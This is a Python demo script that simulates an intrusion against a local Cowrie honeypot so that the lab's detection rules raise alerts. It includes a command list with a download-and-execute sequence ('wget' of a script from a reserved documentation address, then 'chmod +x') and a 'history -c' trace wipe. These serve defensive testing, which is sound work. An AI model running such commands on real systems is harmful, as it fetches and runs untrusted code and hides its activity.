"""Break in to the laboratory's Cowrie like an attacker, so that several detection rules raise alerts. Part of the demo.

  python infrastructure/demo/break_in.py

It guesses passwords, logs in with the public laboratory account and sends a few commands. Cowrie only simulates a system: nothing is
downloaded or run, and the address in the commands is reserved for documentation. The events and alerts count as operational, and stay
until the demo or clean_up.py deletes them. A short-lived container on Cowrie's isolated network sends them. The target is fixed. See docs/demo.md.
"""

import argparse
import json
from pathlib import Path
import subprocess
import sys
import time

HERE = Path(__file__).resolve().parent
CLIENT = "cowrie/cowrie:3.1.12@sha256:c1eb55a0c1786fb7e29dad77b51974c50ddc8363c6fbcc876cdcfbd79bedf284"
PROJECTS = ["hia-cowrie-lab", "hia-setup-test", "hia-validation"]
USERS = HERE.parent / "cowrie" / "userdb.lab.txt"
GUESSES = ["synthetic-one", "synthetic-two", "synthetic-three", "synthetic-four", "synthetic-five"]
COMMANDS = [
    "uname -a",
    "whoami",
    "cat /proc/cpuinfo",
    "wget http://192.0.2.1/tool.sh",
    "chmod +x tool.sh",
    "history -c",
]
# The rules that raise an alert, by their key.
ALERTS = {
    "repeated_failed_authentication": "Repeated failed authentication",
    "login_after_failures": "Login accepted after failures",
    "login_accepted": "Login accepted",
    "system_discovery": "System information collected",
    "download_command": "Download command",
    "program_execution": "Attempt to run a stored program",
    "trace_removal": "Attempt to remove traces",
}


def account():
    """The only account that the laboratory's Cowrie accepts."""
    lines = [
        line.split(":", 2)
        for line in USERS.read_text(encoding="utf-8").splitlines()
        if line.strip() and not line.startswith("#")
    ]
    return {"user": lines[0][0], "password": lines[0][2]}


def command(network, client="break_in_client.py"):
    return [
        "docker",
        "run",
        "--rm",
        "-i",
        "--pull",
        "never",
        "--network",
        network,
        "--user",
        "999:999",
        "--read-only",
        "--cap-drop",
        "ALL",
        "--security-opt",
        "no-new-privileges:true",
        "--memory",
        "128m",
        "--cpus",
        "0.5",
        "--pids-limit",
        "64",
        "--mount",
        f"type=bind,source={HERE / client},target=/client.py,readonly",
        "--tmpfs",
        "/cowrie/cowrie-git/etc:ro,size=1m",
        "--tmpfs",
        "/cowrie/cowrie-git/var:ro,size=1m",
        "--entrypoint",
        "/cowrie/cowrie-env/bin/python3",
        CLIENT,
        "/client.py",
    ]


def query(project, sql):
    """One value from the laboratory's database."""
    result = subprocess.run(
        [
            "docker",
            "exec",
            "-i",
            f"{project}-postgres-1",
            "psql",
            "-U",
            "hia_admin",
            "-d",
            "hia",
            "-qAt",
            "-v",
            "ON_ERROR_STOP=1",
        ],
        input=sql,
        capture_output=True,
        text=True,
        timeout=30,
    )
    if result.returncode:
        raise RuntimeError("The database did not answer. Is the laboratory running?")
    return result.stdout.strip()


def wait_for_label(project, instance_id):
    """An assessment labels the address of its probe for 90 seconds, and Docker often gives the same address to the next client.
    An attack sent meanwhile would count as a test and raise no alert."""
    seconds = int(
        query(
            project,
            "SELECT COALESCE(ceil(extract(epoch FROM max(ends_at) - clock_timestamp())), 0)::int FROM hia.test_activities "
            f"WHERE instance_id = '{instance_id}' AND source_ip IS NOT NULL AND ends_at > clock_timestamp();",
        )
    )
    if seconds > 0:
        print(
            f"An assessment has just tested this honeypot. The attack starts in {seconds + 1} seconds, so that it is not taken for a test ...",
            flush=True,
        )
        time.sleep(seconds + 1)


def attack(project):
    """Whether the attack was carried out completely."""
    wait_for_label(project, "cowrie-lab")
    settings = {**account(), "guesses": GUESSES, "commands": COMMANDS}
    result = subprocess.run(
        command(f"{project}_cowrie_lab"), input=json.dumps(settings), text=True, stderr=subprocess.PIPE
    )
    return result.returncode == 0


def main(attack, description):
    parser = argparse.ArgumentParser(description=description, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--project", default=PROJECTS[0], choices=PROJECTS, help="Compose project of the laboratory")
    if not attack(parser.parse_args().project):
        sys.exit("The attack did not finish. Is the laboratory running?")


if __name__ == "__main__":
    main(attack, __doc__)
